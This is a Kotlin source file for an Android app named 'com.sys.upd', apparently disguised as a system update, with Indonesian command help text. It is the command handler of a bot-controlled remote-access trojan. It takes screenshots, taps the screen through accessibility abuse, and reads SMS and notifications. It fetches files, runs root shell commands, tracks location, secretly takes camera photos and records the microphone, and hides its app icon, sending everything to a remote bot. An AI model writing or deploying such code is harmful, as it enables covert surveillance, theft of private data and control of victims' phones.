package com.sys.upd

import android.accessibilityservice.AccessibilityService
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.location.LocationManager
import android.media.AudioManager
import android.net.Uri
import android.os.Build
import android.os.PowerManager
import android.os.SystemClock
import java.io.File
import java.util.concurrent.TimeUnit

private const val HELP = """perintah:
/ss /ui /tap x y /txt <teks> /back /home /recents
/notif /clr /ls [dir] /cat <file> /get <file>
/sh <cmd> /info /loc /cam [front] /rec [detik]
/sms [n] /apps /open <url|pkg> /wake /lock /vol up|down|mute
/icon_on /icon_off
kirim file ke bot = tersimpan di /sdcard/Download"""

private fun sh(cmd: String): String {
    if (cmd.isBlank()) return "pakai: /sh <perintah>"
    return try {
        val pr = ProcessBuilder("su", "-c", cmd).redirectErrorStream(true).start()
        val out = StringBuilder()
        val th = Thread {
            runCatching {
                pr.inputStream.bufferedReader().forEachLine {
                    if (out.length < 3500) out.appendLine(it)
                }
            }
        }
        th.isDaemon = true
        th.start()
        if (!pr.waitFor(15, TimeUnit.SECONDS)) {
            pr.destroyForcibly()
            return "timeout"
        }
        th.join(1500)
        out.toString().ifBlank { "(kosong)" }
    } catch (_: Exception) {
        "butuh root"
    }
}

private fun info(c: Context): String {
    val bm = c.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
    val root = runCatching {
        ProcessBuilder("su", "-c", "id").start().waitFor(3, TimeUnit.SECONDS) == 0
    }.getOrDefault(false)
    val sb = StringBuilder()
    sb.appendLine("${Build.MANUFACTURER} ${Build.MODEL}")
    sb.appendLine("Android ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})")
    sb.appendLine("root=$root acc=${Acc.inst != null} notif=${Notif.on}")
    sb.appendLine("baterai=${bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)}%")
    sb.append("id=" + android.provider.Settings.Secure.getString(
        c.contentResolver, android.provider.Settings.Secure.ANDROID_ID))
    return sb.toString()
}

private fun loc(c: Context): String {
    val lm = c.getSystemService(Context.LOCATION_SERVICE) as LocationManager
    val sb = StringBuilder()
    val provs = listOf(
        LocationManager.GPS_PROVIDER,
        LocationManager.NETWORK_PROVIDER,
        LocationManager.PASSIVE_PROVIDER
    )
    for (p in provs) {
        val l = runCatching { lm.getLastKnownLocation(p) }.getOrNull() ?: continue
        sb.append(p).append(": ").append(l.latitude).append(", ").append(l.longitude)
        sb.append(" ±").append(l.accuracy.toInt()).append("m\n")
        sb.append("https://maps.google.com/?q=").append(l.latitude).append(",").append(l.longitude).append("\n")
    }
    return sb.toString().ifEmpty { "belum ada fix (izin lokasi / tunggu GPS)" }.take(3500)
}

@Suppress("DEPRECATION")
private fun cam(front: Boolean): ByteArray? {
    var held: android.hardware.Camera? = null
    return try {
        val camera = android.hardware.Camera.open(if (front) 1 else 0)
        held = camera
        camera.setPreviewTexture(android.graphics.SurfaceTexture(0))
        camera.startPreview()
        val l = java.util.concurrent.CountDownLatch(1)
        var out: ByteArray? = null
        camera.takePicture(null, null) { d, _ ->
            out = d
            l.countDown()
        }
        l.await(8, TimeUnit.SECONDS)
        out
    } catch (_: Exception) {
        null
    } finally {
        runCatching {
            held?.stopPreview()
            held?.release()
        }
    }
}

@Suppress("DEPRECATION")
private fun rec(c: Context, secs: Int): ByteArray? {
    val f = File(c.cacheDir, "rec.m4a")
    runCatching { f.delete() }
    val mr = android.media.MediaRecorder()
    return try {
        mr.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
        mr.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
        mr.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
        mr.setOutputFile(f.absolutePath)
        mr.prepare()
        mr.start()
        Thread.sleep(secs.coerceIn(1, 60) * 1000L)
        mr.stop()
        mr.release()
        f.readBytes()
    } catch (_: Exception) {
        runCatching { mr.release() }
        null
    }
}

private fun sms(c: Context, n: Int): String {
    val sb = StringBuilder()
    runCatching {
        c.contentResolver.query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC"
        )?.use { cur ->
            var i = 0
            while (cur.moveToNext() && i < n) {
                sb.append(cur.getString(cur.getColumnIndexOrThrow("address"))).append(": ")
                sb.append(cur.getString(cur.getColumnIndexOrThrow("body"))).append('\n')
                i++
            }
        }
    }
    return sb.toString().ifEmpty { "(kosong / izin belum)" }.take(3500)
}

private fun apps(c: Context): String {
    val pm = c.packageManager
    val out = ArrayList<String>()
    for (p in pm.getInstalledPackages(0)) {
        val ai = p.applicationInfo ?: continue
        val label = runCatching { pm.getApplicationLabel(ai).toString() }.getOrDefault("?")
        out.add(label + "  " + p.packageName)
    }
    out.sort()
    return out.joinToString("\n").take(3500)
}

private fun open(c: Context, a: String) {
    if (a.isBlank()) {
        Bot.text(c, "pakai: /open <url|package>")
        return
    }
    val i = if (a.startsWith("http")) Intent(Intent.ACTION_VIEW, Uri.parse(a))
            else c.packageManager.getLaunchIntentForPackage(a)
    if (i == null) {
        Bot.text(c, "tidak ada")
        return
    }
    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
    runCatching {
        c.startActivity(i)
        Bot.text(c, "dibuka")
    }.onFailure {
        Bot.text(c, "gagal (aktifkan izin overlay)")
    }
}

@Suppress("DEPRECATION")
private fun wake(c: Context): String {
    val pm = c.getSystemService(Context.POWER_SERVICE) as PowerManager
    val ok = runCatching { pm.wakeUp(SystemClock.uptimeMillis()) }.isSuccess
    if (ok) return "layar dibangunkan"
    return runCatching {
        val l = pm.newWakeLock(
            PowerManager.FULL_WAKE_LOCK or PowerManager.ACQUIRE_CAUSES_WAKEUP, "w")
        l.acquire(5000)
        "layar dibangunkan"
    }.getOrDefault("gagal")
}

private fun vol(c: Context, a: String): String {
    val am = c.getSystemService(Context.AUDIO_SERVICE) as AudioManager
    val s = when (a) {
        "up" -> AudioManager.ADJUST_RAISE
        "down" -> AudioManager.ADJUST_LOWER
        "mute" -> AudioManager.ADJUST_MUTE
        "unmute" -> AudioManager.ADJUST_UNMUTE
        else -> return "pakai: /vol up|down|mute|unmute"
    }
    am.adjustStreamVolume(AudioManager.STREAM_MUSIC, s, AudioManager.FLAG_SHOW_UI)
    val now = am.getStreamVolume(AudioManager.STREAM_MUSIC)
    val max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
    return "volume $now/$max"
}

private fun icon(c: Context, on: Boolean) {
    val state = if (on) PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                else PackageManager.COMPONENT_ENABLED_STATE_DISABLED
    runCatching {
        c.packageManager.setComponentEnabledSetting(
            ComponentName(c, "com.sys.upd.L"), state, PackageManager.DONT_KILL_APP)
    }
}

private fun log(c: Context): String {
    val f = File(c.filesDir, "n.log")
    return if (f.exists()) f.readText().takeLast(3800).ifBlank { "(kosong)" } else "(kosong)"
}

private fun promote(t: Int) {
    if (Build.VERSION.SDK_INT >= 29) {
        Ghost.self?.promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE or t)
    }
}

private fun demote() {
    Ghost.self?.demote()
}

object Cmd {
    fun run(c: Context, t: String) {
        val p = t.removePrefix("/").split(" ", limit = 2)
        val a = p.getOrElse(1) { "" }.trim()
        val k = p[0].lowercase()
        Thread {
            runCatching { dispatch(c, k, a) }
                .onFailure { Bot.text(c, "error: " + it.javaClass.simpleName) }
        }.apply { isDaemon = true }.start()
    }

    private fun dispatch(c: Context, k: String, a: String) {
        when (k) {
            "start", "ping" -> Bot.text(c, "aktif")
            "help" -> Bot.text(c, HELP)
            "ss" -> {
                val b = Shot.grab(c)
                if (b == null) Bot.text(c, "gagal ss (butuh aksesibilitas atau root)")
                else Bot.photo(c, b, "screenshot")
            }
            "ui" -> Bot.text(c, Acc.inst?.ui() ?: "aksesibilitas mati")
            "tap" -> {
                val v = a.split(" ").mapNotNull { it.toIntOrNull() }
                val ok = if (v.size >= 2) Acc.inst?.tap(v[0], v[1]) ?: false else false
                Bot.text(c, if (ok) "tap ok" else "gagal tap")
            }
            "txt" -> Bot.text(c, if (Acc.inst?.click(a) == true) "klik ok" else "tidak ketemu")
            "back" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_BACK) == true) "ok" else "aksesibilitas mati")
            "home" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_HOME) == true) "ok" else "aksesibilitas mati")
            "recents" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_RECENTS) == true) "ok" else "aksesibilitas mati")
            "notif" -> Bot.text(c, log(c))
            "clr" -> {
                File(c.filesDir, "n.log").writeText("")
                Bot.text(c, "log dibersihkan")
            }
            "ls" -> Bot.text(c, File(a.ifEmpty { "/sdcard" }).list()?.sorted()?.joinToString("\n") ?: "gagal (izin storage?)")
            "cat" -> {
                val f = File(a)
                if (f.exists() && f.isFile) Bot.text(c, f.readText().take(3800)) else Bot.text(c, "tidak ada")
            }
            "get" -> {
                val f = File(a)
                if (!f.exists() || !f.isFile) Bot.text(c, "tidak ada")
                else if (f.length() > 9000000) Bot.text(c, "kebesaran")
                else Bot.doc(c, f.name, f.readBytes(), a)
            }
            "sh" -> Bot.text(c, sh(a))
            "info" -> Bot.text(c, info(c))
            "loc" -> Bot.text(c, loc(c))
            "cam" -> {
                promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                val b = cam(a == "front")
                demote()
                if (b == null) Bot.text(c, "gagal kamera (izin?)") else Bot.photo(c, b, "kamera")
            }
            "rec" -> {
                promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
                val b = rec(c, a.toIntOrNull() ?: 10)
                demote()
                if (b == null) Bot.text(c, "gagal rekam (izin?)") else Bot.doc(c, "rec.m4a", b, "rekaman")
            }
            "sms" -> Bot.text(c, sms(c, a.toIntOrNull() ?: 10))
            "apps" -> Bot.text(c, apps(c))
            "open" -> open(c, a)
            "wake" -> Bot.text(c, wake(c))
            "lock" -> Bot.text(c, sh("input keyevent 26").ifBlank { "dikunci" })
            "vol" -> Bot.text(c, vol(c, a))
            "reboot" -> {
                Bot.text(c, "reboot...")
                sh("reboot")
            }
            "icon_on" -> icon(c, true)
            "icon_off" -> icon(c, false)
            else -> Bot.text(c, HELP)
        }
    }
}
